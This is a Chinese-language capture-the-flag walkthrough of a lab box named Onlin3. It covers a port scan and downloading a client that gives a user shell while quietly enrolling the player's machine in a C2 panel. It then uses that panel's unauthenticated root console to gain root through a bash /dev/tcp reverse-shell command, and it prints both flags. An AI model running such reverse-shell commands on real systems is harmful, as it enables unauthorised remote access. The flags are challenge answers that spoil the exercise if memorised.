# 信息收集
```bash
┌──(kali㉿JYlover)-[~]
└─$ nmap -p- 10.141.30.254
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-23 09:37 +0800
Nmap scan report for bogon (10.141.30.254)
Host is up (0.0014s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8443/tcp open  https-alt

Nmap done: 1 IP address (1 host up) scanned in 7.50 seconds
```

# web
![](file-20261223094204741.png)
直接给出了密码，打上了模糊直接查看源码
![](file-20261223094302903.png)
按照提示下载工具即可登录
```bash
┌──(kali㉿JYlover)-[~/tmp]
└─$ wget http://10.141.30.254/Onlin3Client
--2026-12-23 09:39:23--  http://10.141.30.254/Onlin3Client
Connecting to 172.26.224.1:7890... connected.
Proxy request sent, awaiting response... 200 OK
Length: 915208 (894K) [application/octet-stream]
Saving to: ‘Onlin3Client’

Onlin3Client                                   100%[====================================================================================================>] 893.76K  --.-KB/s    in 0.01s

2026-12-23 09:39:23 (70.5 MB/s) - ‘Onlin3Client’ saved [915208/915208]

┌──(kali㉿JYlover)-[~/tmp]
└─$ ls
exp.py  Onlin3Client
┌──(kali㉿JYlover)-[~/tmp]
└─$ chmod +x Onlin3Client
┌──(kali㉿JYlover)-[~/tmp]
└─$ sudo nano /etc/hosts
┌──(kali㉿JYlover)-[~/tmp]
└─$ ./Onlin3Client
接入密码:
Onlin3 接入客户端 v1.0.3
[*] 连接 onlin3.dsz:8443 ...
[*] 认证成功 · 主机 #1 已上线

[Onlin3] 已上线 · 主机 #1 · 会话身份 fsight
fsight@Onlin3:~$ ls
README.txt  user.txt
fsight@Onlin3:~$ cat user.txt
flag{user-ae096382fa21c14af9bd9c9895cba693}
```
`flag{user-ae096382fa21c14af9bd9c9895cba693}`
# 提权
存在一个README.txt看一下，有个8080的管理端：
```bash
fsight@Onlin3:~$ cat README.txt
Onlin3 终端接入节点
===================
本机为 Onlin3 终端接入节点。

管理端（仅本机回环监听）:
    http://127.0.0.1:8080/
    
fsight@Onlin3:~$ curl 127.0.0.1:8080
<!doctype html>
<html lang="zh-CN"><head><meta charset="utf-8"><title>Onlin3 上线平台</title>
<style>
body{background:#0d1117;color:#c9d1d9;font-family:monospace;margin:24px}
h1{color:#58a6ff} h2{color:#7ee787;border-bottom:1px solid #30363d;padding-bottom:4px}
table{border-collapse:collapse;margin:8px 0} th,td{border:1px solid #30363d;padding:4px 10px;text-align:left}
th{background:#161b22;color:#8b949e}
form{background:#161b22;border:1px solid #30363d;padding:10px;margin:8px 0}
input{background:#0d1117;border:1px solid #30363d;color:#c9d1d9;font-family:monospace;padding:3px 6px}
button{background:#238636;border:0;color:#fff;padding:4px 14px;cursor:pointer}
pre{background:#161b22;border:1px solid #30363d;padding:10px;white-space:pre-wrap;word-break:break-all}
a{color:#58a6ff} .dim{color:#8b949e}
.term{border:1px solid #30363d;border-radius:6px;overflow:hidden;margin:14px 0;background:#0d1117}
.term-bar{background:#161b22;color:#8b949e;font-size:12px;padding:4px 10px;border-bottom:1px solid #30363d}
.term-body{margin:0;padding:10px 12px;white-space:pre-wrap;word-break:break-all;background:#0d1117;border:0}
.term-cmd{color:#7ee787}
</style></head>
<body>
<h1>Onlin3 上线平台</h1>
<p class="dim">127.0.0.1:8080 · internal only · 无需认证</p>
<h2>在线主机</h2>
<table>
<tr><th>ID</th><th>主机名</th><th>用户</th><th>IP</th><th>上线时间</th><th>状态</th><th>agent</th></tr>
<tr><td>1</td><td>JYlover</td><td>kali</td><td>10.141.30.212</td><td>20:41:50</td><td>在线</td><td>无 agent</td></tr>
</table>
<p><a href="/">[刷新]</a>

<h2>在线主机 · 命令执行</h2>
<form method="post" action="/hostcmd">
主机 ID: <input name="id" size="4" value="1">
命令: <input name="cmd" size="70" value="">
<button type="submit">执行</button>
</form>

</body></html>
```
是我们那个工具的管理端，不爱看命令行可以弄出来自己放html文件里浏览器看。
![](file-20261223100821012.png)
这是给我上线C2了。。。这就被钓鱼了。~~还会检测是否使用agent吗~~？
传了gobuster上去扫目录：
![](file-20261223112200475.png)
发现几个路由都看看：
![](file-20261223113053103.png)
console上就写着本地命令执行，还是root，那直接反弹shell了
```bash
curl -s -X POST --data-urlencode "/bin/bash -i >& /dev/tcp/10.141.30.212/8085 0>&1" http://127.0.0.1:8080/console
```
![](file-20261223113429941.png)
```bash
bash: cannot set terminal process group (720): Inappropriate ioctl for device
bash: no job control in this shell
root@Onlin3:/# id
uid=0(root) gid=0(root) groups=0(root)

root@Onlin3:/# cat /root/root.txt 
flag{root-2495f921db5f21779e09ea7c0099fe7b}
```
`flag{root-2495f921db5f21779e09ea7c0099fe7b}`
